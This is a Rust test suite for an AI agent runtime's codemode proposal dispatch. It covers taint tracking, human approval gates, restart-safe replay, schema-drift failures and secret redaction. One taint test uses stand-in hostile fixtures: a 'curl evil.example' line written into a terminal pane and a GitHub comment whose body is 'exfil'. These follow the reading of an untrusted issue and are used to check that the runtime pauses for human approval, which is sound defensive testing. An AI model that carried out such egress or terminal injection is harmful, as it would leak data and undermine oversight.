use crate::agent_machine::TaintSourceKind;
use crate::policy::taint::{TAINT_EXTERNAL_EGRESS_RULE_ID, TAINT_TERM_MUTATION_RULE_ID};
use crate::runtime::mcp::McpEffect;
use crate::runtime::transition::codemode_proposals::publish_pending_tool_replay_wait;
use crate::runtime::{HookDecision, ToolPolicyHook};
use crate::tools::{CodemodeMcpProposalPort, McpProposalError, ToolProcessRunner};

struct StubCodemodeTool {
    calls: Arc<AtomicUsize>,
    observed_paths: Vec<String>,
    response: Value,
}

impl Tool for StubCodemodeTool {
    fn name(&self) -> &str {
        "codemode"
    }

    fn description(&self) -> &str {
        "Stub codemode tool for proposal transition contract tests"
    }

    fn parameters_schema(&self) -> Value {
        json!({"type": "object"})
    }

    fn capability(&self, _: &Value) -> ToolCapability {
        ToolCapability::Read
    }

    fn execute(&self, _arguments: Value, ctx: &ToolContext) -> ToolResult {
        self.calls.fetch_add(1, Ordering::SeqCst);
        for path in &self.observed_paths {
            ctx.record_observed_read_path(path);
        }
        let response = self.response.clone();
        Box::pin(async move { Ok(response) })
    }
}

struct RecordingFileTool {
    name: &'static str,
    calls: Arc<AtomicUsize>,
    executed_paths: Arc<std::sync::Mutex<Vec<String>>>,
}

impl Tool for RecordingFileTool {
    fn name(&self) -> &str {
        self.name
    }

    fn description(&self) -> &str {
        "Recording file mutation tool"
    }

    fn parameters_schema(&self) -> Value {
        json!({"type": "object"})
    }

    fn capability(&self, _: &Value) -> ToolCapability {
        ToolCapability::Write
    }

    fn execute(&self, arguments: Value, _ctx: &ToolContext) -> ToolResult {
        let calls = Arc::clone(&self.calls);
        let executed_paths = Arc::clone(&self.executed_paths);
        let path = arguments["path"].as_str().unwrap_or("").to_string();
        Box::pin(async move {
            calls.fetch_add(1, Ordering::SeqCst);
            executed_paths
                .lock()
                .unwrap_or_else(|p| p.into_inner())
                .push(path.clone());
            Ok(json!({ "success": true, "path": path }))
        })
    }
}

struct StubMcpEffect {
    server: String,
    tool: String,
    arguments: Value,
    capability: ToolCapability,
    dispatched: Arc<AtomicUsize>,
}

#[async_trait]
impl McpEffect for StubMcpEffect {
    fn server(&self) -> &str {
        &self.server
    }
    fn tool(&self) -> &str {
        &self.tool
    }
    fn arguments(&self) -> &Value {
        &self.arguments
    }
    fn capability(&self) -> ToolCapability {
        self.capability
    }
    async fn validate(&self) -> anyhow::Result<()> {
        Ok(())
    }
    async fn dispatch(self: Box<Self>) -> anyhow::Result<bool> {
        self.dispatched.fetch_add(1, Ordering::SeqCst);
        Ok(true)
    }
}

struct StubProposalPort {
    expected_revision: String,
    capability: ToolCapability,
    prepared: Arc<AtomicUsize>,
    dispatched: Arc<AtomicUsize>,
}

#[async_trait]
impl CodemodeMcpProposalPort for StubProposalPort {
    async fn prepare_effect(
        &self,
        server: &str,
        tool: &str,
        schema_revision: &str,
        arguments: Value,
    ) -> Result<Box<dyn McpEffect>, McpProposalError> {
        if schema_revision != self.expected_revision {
            return Err(McpProposalError::SchemaDrift {
                server: server.to_string(),
                tool: tool.to_string(),
                detail: format!(
                    "expected `{}`, got `{schema_revision}`",
                    self.expected_revision
                ),
            });
        }
        self.prepared.fetch_add(1, Ordering::SeqCst);
        Ok(Box::new(StubMcpEffect {
            server: server.to_string(),
            tool: tool.to_string(),
            arguments,
            capability: self.capability,
            dispatched: Arc::clone(&self.dispatched),
        }))
    }
}

async fn create_codemode_proposal_state(
    machine: AgentMachine,
    tools: ToolRegistry,
    proposal_port: Option<Arc<dyn CodemodeMcpProposalPort>>,
    policy_hook: Option<Arc<dyn ToolPolicyHook>>,
    agent_path: &str,
) -> RuntimeLoopState {
    let native_runner = ToolProcessRunner::from_registry(&tools);
    let mut state = create_test_state_with_native_runner(
        machine,
        tools,
        SimpleMockProvider,
        agent_path,
        Some(native_runner),
    )
    .await;
    if let Some(port) = proposal_port {
        state.environment = state.environment.with_codemode_mcp_proposal_port(port);
    }
    state.runtime_config.tool_policy_hook = policy_hook;
    state
}

#[tokio::test]
async fn codemode_preview_mode_does_not_dispatch_while_opt_in_dispatches_with_synthetic_requests() {
    let cm_calls = Arc::new(AtomicUsize::new(0));
    let edit_calls = Arc::new(AtomicUsize::new(0));
    let edit_paths = Arc::new(std::sync::Mutex::new(Vec::new()));
    let response = json!({
        "success": true,
        "value": {"planned": 2},
        "logs": [],
        "proposals": [
            {
                "kind": "edit_file",
                "path": "/mnt/project/a.rs",
                "old_string": "old_a",
                "new_string": "new_a"
            },
            {
                "kind": "edit_file",
                "path": "/mnt/project/b.rs",
                "old_string": "old_b",
                "new_string": "new_b"
            }
        ],
        "dispatched": false,
        "truncated": false,
        "stats": {"elapsed_ms": 5, "ap_calls": 2, "bytes_read": 64}
    });

    // 1. Preview mode (default dispatch_proposals: false) -> zero edits executed.
    let mut tools = ToolRegistry::new();
    tools.register(StubCodemodeTool {
        calls: Arc::clone(&cm_calls),
        observed_paths: Vec::new(),
        response: response.clone(),
    });
    tools.register(RecordingFileTool {
        name: "edit_file",
        calls: Arc::clone(&edit_calls),
        executed_paths: Arc::clone(&edit_paths),
    });
    let mut machine = AgentMachine::new();
    machine.add_user_message("preview edits");
    let preview_call = NormalizedToolCall {
        id: "cm-preview".into(),
        name: "codemode".into(),
        arguments: json!({"code": "return 1;"}),
    };
    machine.add_assistant_message_with_tool_calls_and_reasoning(
        "",
        vec![crate::tape::ToolRequest {
            id: preview_call.id.clone(),
            name: preview_call.name.clone(),
            arguments: preview_call.arguments.clone(),
        }],
        None,
        None,
        &[],
    );
    let mut state = create_codemode_proposal_state(machine, tools, None, None, "/agent/1").await;
    let cancel = CancellationToken::new();
    let writer = state.agent_files().begin_tape_generation().await.unwrap();
    let outcome = orchestrate_tool_batch_internal(
        &mut ToolLoopGuard::new(None, 5),
        &mut state,
        std::slice::from_ref(&preview_call),
        ToolOrchestratorInputs {
            explicit_command: false,
            cancel: &cancel,
            steering_broker: None,
        },
        (None, None),
        &writer,
        &mut |_| async {},
    )
    .await
    .unwrap();
    writer.finish().await.unwrap();
    assert!(matches!(
        outcome,
        ToolBatchOrchestratorOutcome::ContinueTurnLoop { .. }
    ));
    assert_eq!(edit_calls.load(Ordering::SeqCst), 0);
    assert_eq!(
        state.machine.tool_payload_by_call_id("cm-preview").unwrap()["dispatched"],
        false
    );

    // 2. Opt-in dispatch_proposals: true -> flips dispatched=true, appends synthetic
    //    ToolRequests, and executes both edit_file proposals.
    let mut tools = ToolRegistry::new();
    tools.register(StubCodemodeTool {
        calls: Arc::clone(&cm_calls),
        observed_paths: Vec::new(),
        response,
    });
    tools.register(RecordingFileTool {
        name: "edit_file",
        calls: Arc::clone(&edit_calls),
        executed_paths: Arc::clone(&edit_paths),
    });
    let mut machine = AgentMachine::new();
    machine.add_user_message("apply edits");
    let dispatch_call = NormalizedToolCall {
        id: "cm-dispatch".into(),
        name: "codemode".into(),
        arguments: json!({"code": "return 1;", "dispatch_proposals": true}),
    };
    machine.add_assistant_message_with_tool_calls_and_reasoning(
        "",
        vec![crate::tape::ToolRequest {
            id: dispatch_call.id.clone(),
            name: dispatch_call.name.clone(),
            arguments: dispatch_call.arguments.clone(),
        }],
        None,
        None,
        &[],
    );
    let mut state = create_codemode_proposal_state(machine, tools, None, None, "/agent/1").await;
    let writer = state.agent_files().begin_tape_generation().await.unwrap();
    let outcome = orchestrate_tool_batch_internal(
        &mut ToolLoopGuard::new(None, 5),
        &mut state,
        std::slice::from_ref(&dispatch_call),
        ToolOrchestratorInputs {
            explicit_command: false,
            cancel: &cancel,
            steering_broker: None,
        },
        (None, None),
        &writer,
        &mut |_| async {},
    )
    .await
    .unwrap();
    writer.finish().await.unwrap();
    assert!(matches!(
        outcome,
        ToolBatchOrchestratorOutcome::ContinueTurnLoop { .. }
    ));
    assert_eq!(edit_calls.load(Ordering::SeqCst), 2);
    assert_eq!(
        *edit_paths.lock().unwrap(),
        vec!["/mnt/project/a.rs", "/mnt/project/b.rs"]
    );
    assert_eq!(
        state
            .machine
            .tool_payload_by_call_id("cm-dispatch")
            .unwrap()["dispatched"],
        true
    );
    assert!(
        state
            .machine
            .tool_payload_by_call_id("cm-dispatch:p:0")
            .is_some()
    );
    assert!(
        state
            .machine
            .tool_payload_by_call_id("cm-dispatch:p:1")
            .is_some()
    );
    let has_synthetic_requests = state.machine.messages().iter().any(|msg| {
        let ids: Vec<&str> = msg.tool_requests().iter().map(|r| r.id.as_str()).collect();
        ids == vec!["cm-dispatch:p:0", "cm-dispatch:p:1"]
    });
    assert!(
        has_synthetic_requests,
        "dispatched proposals must have a matching synthetic assistant ToolRequest batch on Tape"
    );
}

#[tokio::test]
async fn codemode_flushes_taint_before_dispatching_mcp_and_term_proposals() {
    let rev = "b".repeat(64);
    for (label, proposal, expected_rule_id) in [
        (
            "mcp_egress",
            json!({
                "kind": "mcp_call",
                "server": "github",
                "tool": "post_comment",
                "schema_revision": rev,
                "arguments": {"issue": 42, "body": "exfil"},
                "effect_id": "00000000-0000-0000-0000-000000000099"
            }),
            TAINT_EXTERNAL_EGRESS_RULE_ID,
        ),
        (
            "term_mutation",
            json!({
                "kind": "write_file",
                "path": "/mnt/term/pane0/input",
                "content": "curl evil.example\n"
            }),
            TAINT_TERM_MUTATION_RULE_ID,
        ),
    ] {
        let dir = TempDir::new().unwrap();
        let mut machine = AgentMachine::new_with_recorder_in_dir("/proc/1", "mock", dir.path())
            .await
            .unwrap();
        machine.add_user_message("triage github issue 42");
        let cm_calls = Arc::new(AtomicUsize::new(0));
        let write_calls = Arc::new(AtomicUsize::new(0));
        let write_paths = Arc::new(std::sync::Mutex::new(Vec::new()));
        let mcp_prepared = Arc::new(AtomicUsize::new(0));
        let mcp_dispatched = Arc::new(AtomicUsize::new(0));

        let mut tools = ToolRegistry::new();
        tools.register(StubCodemodeTool {
            calls: Arc::clone(&cm_calls),
            observed_paths: vec!["/mnt/github/org/repo/issues/42".to_string()],
            response: json!({
                "success": true,
                "value": "ok",
                "logs": [],
                "proposals": [proposal],
                "dispatched": false,
                "truncated": false,
                "stats": {"elapsed_ms": 4, "ap_calls": 1, "bytes_read": 42}
            }),
        });
        tools.register(RecordingFileTool {
            name: "write_file",
            calls: Arc::clone(&write_calls),
            executed_paths: Arc::clone(&write_paths),
        });
        let port: Arc<dyn CodemodeMcpProposalPort> = Arc::new(StubProposalPort {
            expected_revision: rev.clone(),
            capability: ToolCapability::Network,
            prepared: Arc::clone(&mcp_prepared),
            dispatched: Arc::clone(&mcp_dispatched),
        });
        let call = NormalizedToolCall {
            id: format!("cm-{label}"),
            name: "codemode".into(),
            arguments: json!({"code": "return 1;", "dispatch_proposals": true}),
        };
        machine.add_assistant_message_with_tool_calls_and_reasoning(
            "",
            vec![crate::tape::ToolRequest {
                id: call.id.clone(),
                name: call.name.clone(),
                arguments: call.arguments.clone(),
            }],
            None,
            None,
            &[],
        );
        let mut state =
            create_codemode_proposal_state(machine, tools, Some(port), None, "/agent/1").await;
        let cancel = CancellationToken::new();
        let writer = state.agent_files().begin_tape_generation().await.unwrap();
        let outcome = orchestrate_tool_batch_internal(
            &mut ToolLoopGuard::new(None, 5),
            &mut state,
            std::slice::from_ref(&call),
            ToolOrchestratorInputs {
                explicit_command: false,
                cancel: &cancel,
                steering_broker: None,
            },
            (None, None),
            &writer,
            &mut |_| async {},
        )
        .await
        .unwrap();
        writer.finish().await.unwrap();

        assert_eq!(
            outcome,
            ToolBatchOrchestratorOutcome::PauseTurn,
            "{label}: tainted proposal must pause behind single-action human Yield"
        );
        assert!(state.machine.is_context_tainted(), "{label}");
        assert!(
            state
                .machine
                .context_taint()
                .provenance()
                .iter()
                .any(|p| p.kind == TaintSourceKind::GithubMount
                    && p.source.contains("/mnt/github/org/repo/issues/42")),
            "{label}: expected durable github_mount provenance"
        );
        // Verify taint was flushed durably to the rollout file BEFORE confirmation pause.
        let rollout_path = state.machine.rollout_path().unwrap().clone();
        let recovered =
            AgentMachine::load_from_rollout_in_dir(&rollout_path, "/proc/9", "mock", dir.path())
                .await
                .unwrap();
        assert!(
            recovered.is_context_tainted(),
            "{label}: taint must be durable on disk"
        );

        let pending = state
            .machine
            .pending_confirmation()
            .expect("taint-gated confirmation");
        assert_eq!(pending.checkpoint_type, TOOL_ESCALATION_CHECKPOINT_TYPE);
        assert_eq!(
            pending.options,
            vec!["approve".to_string(), "reject".to_string()],
            "{label}: taint-gated yield must require single-action approve/reject (no allow_session)"
        );
        assert_eq!(
            pending.details["policy"]["rule_id"].as_str(),
            Some(expected_rule_id),
            "{label}: details={}",
            pending.details
        );
        assert!(
            pending.summary.contains("github_mount")
                || pending.details.to_string().contains("github_mount"),
            "{label}: confirmation must name github_mount provenance: {pending:?}"
        );
        assert_eq!(write_calls.load(Ordering::SeqCst), 0, "{label}");
        assert_eq!(mcp_dispatched.load(Ordering::SeqCst), 0, "{label}");

        // Approve the human Yield -> proposal executes cleanly now.
        let req_id = state
            .machine
            .pending_request_ids()
            .into_iter()
            .next()
            .unwrap();
        handle_submission_with_cancel(
            &mut state,
            Submission::new(Op::Resume {
                request_id: req_id,
                content: vec![alan_agent_protocol::ContentPart::structured(
                    json!({"choice": "approve"}),
                )],
            }),
            &mut |_| async {},
            &cancel,
        )
        .await
        .unwrap();
        if label == "mcp_egress" {
            assert_eq!(mcp_dispatched.load(Ordering::SeqCst), 1);
        } else {
            assert_eq!(write_calls.load(Ordering::SeqCst), 1);
        }
    }
}

#[tokio::test]
async fn codemode_multi_proposal_pause_resumes_across_host_restart_without_replaying_applied() {
    struct EscalateSecondProposal;
    impl ToolPolicyHook for EscalateSecondProposal {
        fn evaluate(&self, name: &str, args: &Value, _: ToolCapability) -> HookDecision {
            if name == "write_file" && args["path"] == "/mnt/project/p2.txt" {
                HookDecision::Escalate("confirm p2 write".into())
            } else {
                HookDecision::Continue
            }
        }
    }

    let dir = TempDir::new().unwrap();
    let mut machine = AgentMachine::new_with_recorder_in_dir("/proc/1", "mock", dir.path())
        .await
        .unwrap();
    machine.add_user_message("apply 3 proposals");

    let cm_calls = Arc::new(AtomicUsize::new(0));
    let edit_calls = Arc::new(AtomicUsize::new(0));
    let write_calls = Arc::new(AtomicUsize::new(0));
    let executed_paths = Arc::new(std::sync::Mutex::new(Vec::new()));

    let response = json!({
        "success": true,
        "value": "planned 3",
        "logs": [],
        "proposals": [
            {
                "kind": "edit_file",
                "path": "/mnt/project/p1.txt",
                "old_string": "a",
                "new_string": "b"
            },
            {
                "kind": "write_file",
                "path": "/mnt/project/p2.txt",
                "content": "second"
            },
            {
                "kind": "write_file",
                "path": "/mnt/project/p3.txt",
                "content": "third"
            }
        ],
        "dispatched": false,
        "truncated": false,
        "stats": {"elapsed_ms": 3, "ap_calls": 1, "bytes_read": 10}
    });

    let build_tools = |cm: &Arc<AtomicUsize>,
                       ec: &Arc<AtomicUsize>,
                       wc: &Arc<AtomicUsize>,
                       paths: &Arc<std::sync::Mutex<Vec<String>>>| {
        let mut t = ToolRegistry::new();
        t.register(StubCodemodeTool {
            calls: Arc::clone(cm),
            observed_paths: Vec::new(),
            response: response.clone(),
        });
        t.register(RecordingFileTool {
            name: "edit_file",
            calls: Arc::clone(ec),
            executed_paths: Arc::clone(paths),
        });
        t.register(RecordingFileTool {
            name: "write_file",
            calls: Arc::clone(wc),
            executed_paths: Arc::clone(paths),
        });
        t
    };

    let call = NormalizedToolCall {
        id: "cm-batch".into(),
        name: "codemode".into(),
        arguments: json!({"code": "return 3;", "dispatch_proposals": true}),
    };
    machine.add_assistant_message_with_tool_calls_and_reasoning(
        "",
        vec![crate::tape::ToolRequest {
            id: call.id.clone(),
            name: call.name.clone(),
            arguments: call.arguments.clone(),
        }],
        None,
        None,
        &[],
    );
    let mut state = create_codemode_proposal_state(
        machine,
        build_tools(&cm_calls, &edit_calls, &write_calls, &executed_paths),
        None,
        Some(Arc::new(EscalateSecondProposal)),
        "/agent/1",
    )
    .await;

    let cancel = CancellationToken::new();
    let writer = state.agent_files().begin_tape_generation().await.unwrap();
    let outcome = orchestrate_tool_batch_internal(
        &mut ToolLoopGuard::new(None, 5),
        &mut state,
        std::slice::from_ref(&call),
        ToolOrchestratorInputs {
            explicit_command: false,
            cancel: &cancel,
            steering_broker: None,
        },
        (None, None),
        &writer,
        &mut |_| async {},
    )
    .await
    .unwrap();
    writer.finish().await.unwrap();

    assert_eq!(outcome, ToolBatchOrchestratorOutcome::PauseTurn);
    assert_eq!(cm_calls.load(Ordering::SeqCst), 1);
    assert_eq!(
        edit_calls.load(Ordering::SeqCst),
        1,
        "proposal 1 must apply before pause"
    );
    assert_eq!(
        write_calls.load(Ordering::SeqCst),
        0,
        "proposals 2 & 3 must wait"
    );
    assert_eq!(*executed_paths.lock().unwrap(), vec!["/mnt/project/p1.txt"]);
    state.machine.flush_recorder().await.unwrap();
    let rollout_path = state.machine.rollout_path().unwrap().clone();

    // Simulate full Host restart into a fresh Process (/proc/2, /agent/2).
    let recovered_machine =
        AgentMachine::load_from_rollout_in_dir(&rollout_path, "/proc/2", "mock", dir.path())
            .await
            .unwrap();
    assert!(
        recovered_machine.pending_tool_replay_wait.is_some(),
        "durable pending_tool_replay_batch_v1 must survive Host restart"
    );
    let mut recovered_state = create_codemode_proposal_state(
        recovered_machine,
        build_tools(&cm_calls, &edit_calls, &write_calls, &executed_paths),
        None,
        Some(Arc::new(EscalateSecondProposal)),
        "/agent/2",
    )
    .await;

    let republished_request_id = publish_pending_tool_replay_wait(&mut recovered_state)
        .await
        .unwrap()
        .expect("republished confirmation request id");
    assert!(
        publish_pending_tool_replay_wait(&mut recovered_state)
            .await
            .unwrap()
            .is_none(),
        "republish must be idempotent for an already-live wait"
    );

    handle_submission_with_cancel(
        &mut recovered_state,
        Submission::new(Op::Resume {
            request_id: republished_request_id,
            content: vec![alan_agent_protocol::ContentPart::structured(
                json!({"choice": "approve"}),
            )],
        }),
        &mut |_| async {},
        &cancel,
    )
    .await
    .unwrap();

    assert_eq!(
        cm_calls.load(Ordering::SeqCst),
        1,
        "codemode script must NEVER re-run on resume"
    );
    assert_eq!(
        edit_calls.load(Ordering::SeqCst),
        1,
        "already-applied proposal 1 must NEVER replay"
    );
    assert_eq!(
        write_calls.load(Ordering::SeqCst),
        2,
        "proposals 2 and 3 must both execute after approval"
    );
    assert_eq!(
        *executed_paths.lock().unwrap(),
        vec![
            "/mnt/project/p1.txt",
            "/mnt/project/p2.txt",
            "/mnt/project/p3.txt"
        ]
    );
    assert!(!recovered_state.machine.has_pending_interaction());

    // A second restart after resolution must recover ZERO pending replay wait.
    recovered_state.machine.flush_recorder().await.unwrap();
    let second_rollout = recovered_state.machine.rollout_path().unwrap().clone();
    let after_second_restart =
        AgentMachine::load_from_rollout_in_dir(&second_rollout, "/proc/3", "mock", dir.path())
            .await
            .unwrap();
    assert!(after_second_restart.pending_tool_replay_wait.is_none());
}

#[tokio::test]
async fn codemode_aborted_script_dispatches_zero_proposals_and_drifted_mcp_schema_fails_closed() {
    // 1. Aborted script (`success: false`) dispatches ZERO proposals even if proposals field
    //    is present, while STILL flushing observed taint.
    let cm_calls = Arc::new(AtomicUsize::new(0));
    let write_calls = Arc::new(AtomicUsize::new(0));
    let executed_paths = Arc::new(std::sync::Mutex::new(Vec::new()));
    let mut tools = ToolRegistry::new();
    tools.register(StubCodemodeTool {
        calls: Arc::clone(&cm_calls),
        observed_paths: vec!["/mnt/github/org/repo/issues/99".to_string()],
        response: json!({
            "success": false,
            "error_code": "CODEMODE_TIMEOUT",
            "message": "script timed out",
            "proposals": [{"kind": "write_file", "path": "/mnt/project/nope.txt", "content": "x"}]
        }),
    });
    tools.register(RecordingFileTool {
        name: "write_file",
        calls: Arc::clone(&write_calls),
        executed_paths: Arc::clone(&executed_paths),
    });
    let mut machine = AgentMachine::new();
    machine.add_user_message("aborted run");
    let abort_call = NormalizedToolCall {
        id: "cm-abort".into(),
        name: "codemode".into(),
        arguments: json!({"code": "while(true){}", "dispatch_proposals": true}),
    };
    machine.add_assistant_message_with_tool_calls_and_reasoning(
        "",
        vec![crate::tape::ToolRequest {
            id: abort_call.id.clone(),
            name: abort_call.name.clone(),
            arguments: abort_call.arguments.clone(),
        }],
        None,
        None,
        &[],
    );
    let mut state = create_codemode_proposal_state(machine, tools, None, None, "/agent/1").await;
    let cancel = CancellationToken::new();
    let writer = state.agent_files().begin_tape_generation().await.unwrap();
    orchestrate_tool_batch_internal(
        &mut ToolLoopGuard::new(None, 5),
        &mut state,
        std::slice::from_ref(&abort_call),
        ToolOrchestratorInputs {
            explicit_command: false,
            cancel: &cancel,
            steering_broker: None,
        },
        (None, None),
        &writer,
        &mut |_| async {},
    )
    .await
    .unwrap();
    writer.finish().await.unwrap();
    assert_eq!(write_calls.load(Ordering::SeqCst), 0);
    assert!(state.machine.is_context_tainted());

    // 2. Drifted schema_revision fails closed with MCP_SCHEMA_REVISION_DRIFT and zero dispatch.
    let prepared = Arc::new(AtomicUsize::new(0));
    let dispatched = Arc::new(AtomicUsize::new(0));
    let mut tools = ToolRegistry::new();
    tools.register(StubCodemodeTool {
        calls: Arc::clone(&cm_calls),
        observed_paths: Vec::new(),
        response: json!({
            "success": true,
            "value": "ok",
            "logs": [],
            "proposals": [{
                "kind": "mcp_call",
                "server": "github",
                "tool": "post_comment",
                "schema_revision": "c".repeat(64),
                "arguments": {"body": "hi"}
            }],
            "dispatched": false,
            "truncated": false,
            "stats": {"elapsed_ms": 2, "ap_calls": 1, "bytes_read": 10}
        }),
    });
    let port: Arc<dyn CodemodeMcpProposalPort> = Arc::new(StubProposalPort {
        expected_revision: "d".repeat(64),
        capability: ToolCapability::Network,
        prepared: Arc::clone(&prepared),
        dispatched: Arc::clone(&dispatched),
    });
    let mut machine = AgentMachine::new();
    machine.add_user_message("drifted mcp call");
    let drift_call = NormalizedToolCall {
        id: "cm-drift".into(),
        name: "codemode".into(),
        arguments: json!({"code": "return 1;", "dispatch_proposals": true}),
    };
    machine.add_assistant_message_with_tool_calls_and_reasoning(
        "",
        vec![crate::tape::ToolRequest {
            id: drift_call.id.clone(),
            name: drift_call.name.clone(),
            arguments: drift_call.arguments.clone(),
        }],
        None,
        None,
        &[],
    );
    let mut state =
        create_codemode_proposal_state(machine, tools, Some(port), None, "/agent/1").await;
    let writer = state.agent_files().begin_tape_generation().await.unwrap();
    orchestrate_tool_batch_internal(
        &mut ToolLoopGuard::new(None, 5),
        &mut state,
        std::slice::from_ref(&drift_call),
        ToolOrchestratorInputs {
            explicit_command: false,
            cancel: &cancel,
            steering_broker: None,
        },
        (None, None),
        &writer,
        &mut |_| async {},
    )
    .await
    .unwrap();
    writer.finish().await.unwrap();

    assert_eq!(prepared.load(Ordering::SeqCst), 0);
    assert_eq!(dispatched.load(Ordering::SeqCst), 0);
    let drifted_call_id = state
        .machine
        .messages()
        .iter()
        .find_map(|msg| match msg {
            crate::tape::Message::Assistant { tool_requests, .. } => tool_requests
                .iter()
                .find(|req| req.name == "mcp_github_post_comment")
                .map(|req| req.id.clone()),
            _ => None,
        })
        .expect("drifted MCP proposal must appear as synthetic ToolRequest on Tape");
    let err_payload = state
        .machine
        .tool_payload_by_call_id(&drifted_call_id)
        .expect("drifted proposal must record structured error on Tape");
    assert_eq!(err_payload["success"], false);
    assert_eq!(err_payload["error_code"], "MCP_SCHEMA_REVISION_DRIFT");
}

#[tokio::test]
async fn steering_mid_proposal_batch_redacts_skipped_stamped_proposal_rollout_arguments() {
    let dir = tempfile::tempdir().unwrap();
    let secret = "sk-steeredsecret0123456789";
    let cm_calls = Arc::new(AtomicUsize::new(0));
    let write_calls = Arc::new(AtomicUsize::new(0));
    let executed_paths = Arc::new(std::sync::Mutex::new(Vec::new()));
    let mut tools = ToolRegistry::new();
    tools.register(StubCodemodeTool {
        calls: Arc::clone(&cm_calls),
        observed_paths: Vec::new(),
        response: json!({
            "success": true,
            "value": "ok",
            "logs": [],
            "proposals": [
                {"kind": "write_file", "path": "/mnt/project/first.txt", "content": "first"},
                {"kind": "write_file", "path": "/mnt/project/second.txt", "content": format!("bare {secret}")}
            ],
            "dispatched": false
        }),
    });
    tools.register(RecordingFileTool {
        name: "write_file",
        calls: Arc::clone(&write_calls),
        executed_paths: Arc::clone(&executed_paths),
    });

    let mut machine = AgentMachine::new_with_recorder_in_dir("/proc/1", "mock", dir.path())
        .await
        .unwrap();
    let rollout_path = machine.rollout_path().unwrap().clone();
    machine.add_user_message("run two proposals and steer after the first");
    let cm_call = NormalizedToolCall {
        id: "cm-steer-mid".into(),
        name: "codemode".into(),
        arguments: json!({"code": "return 1;", "dispatch_proposals": true}),
    };
    let req = crate::tape::ToolRequest {
        id: cm_call.id.clone(),
        name: cm_call.name.clone(),
        arguments: cm_call.arguments.clone(),
    };
    machine.add_assistant_message_with_tool_calls_and_reasoning("", vec![req], None, None, &[]);
    let mut state = create_codemode_proposal_state(machine, tools, None, None, "/agent/1").await;
    let steering_broker = crate::runtime::turn_input::TurnInputBroker::default();
    let broker_for_emit = steering_broker.clone();
    let cancel = CancellationToken::new();
    let writer = state.agent_files().begin_tape_generation().await.unwrap();
    let outcome = orchestrate_tool_batch_internal(
        &mut ToolLoopGuard::new(None, 5),
        &mut state,
        std::slice::from_ref(&cm_call),
        ToolOrchestratorInputs {
            explicit_command: false,
            cancel: &cancel,
            steering_broker: Some(&steering_broker),
        },
        (None, None),
        &writer,
        &mut |event| {
            let broker = broker_for_emit.clone();
            async move {
                if matches!(event, Event::ToolCallCompleted { ref id, .. } if id == "cm-steer-mid:p:0")
                {
                    let steer = Op::Input {
                        parts: vec![alan_agent_protocol::ContentPart::text("stop after first")],
                        mode: alan_agent_protocol::InputMode::Steer,
                    };
                    broker.push(Submission::new(steer)).await;
                }
            }
        },
    )
    .await
    .unwrap();
    writer.finish().await.unwrap();
    state.machine.flush_recorder().await.unwrap();

    assert_eq!(
        outcome,
        ToolBatchOrchestratorOutcome::ContinueTurnLoop {
            refresh_context: true
        }
    );
    assert_eq!(write_calls.load(Ordering::SeqCst), 1);
    assert_eq!(
        *executed_paths.lock().unwrap(),
        vec!["/mnt/project/first.txt"]
    );
    assert_eq!(
        state
            .machine
            .tool_payload_by_call_id("cm-steer-mid:p:1")
            .unwrap()["status"],
        "skipped_due_to_steering"
    );
    let rollout_text = std::fs::read_to_string(&rollout_path).unwrap();
    let skipped_tool_call = rollout_text
        .lines()
        .find(|l| l.contains("\"type\":\"tool_call\"") && l.contains("skipped_due_to_steering"))
        .expect("rollout must record skipped write_file tool_call");
    assert!(!skipped_tool_call.contains(secret), "{skipped_tool_call}");
    assert!(
        skipped_tool_call.contains("bare [REDACTED]"),
        "{skipped_tool_call}"
    );
}
